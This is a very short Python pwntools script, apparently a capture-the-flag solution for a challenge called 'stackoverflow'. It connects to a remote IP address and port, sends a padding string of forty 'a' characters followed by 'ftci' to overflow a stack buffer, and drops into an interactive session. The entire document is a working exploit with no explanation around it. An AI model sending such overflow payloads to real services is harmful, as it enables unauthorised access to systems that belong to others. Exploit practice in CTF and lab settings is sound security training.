#!/usr/bin/env python3

from pwn import *

#conn = process("./stackoverflow")
conn = remote("143.244.152.111", 42001)

conn.sendline("aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaftci")

conn.interactive()
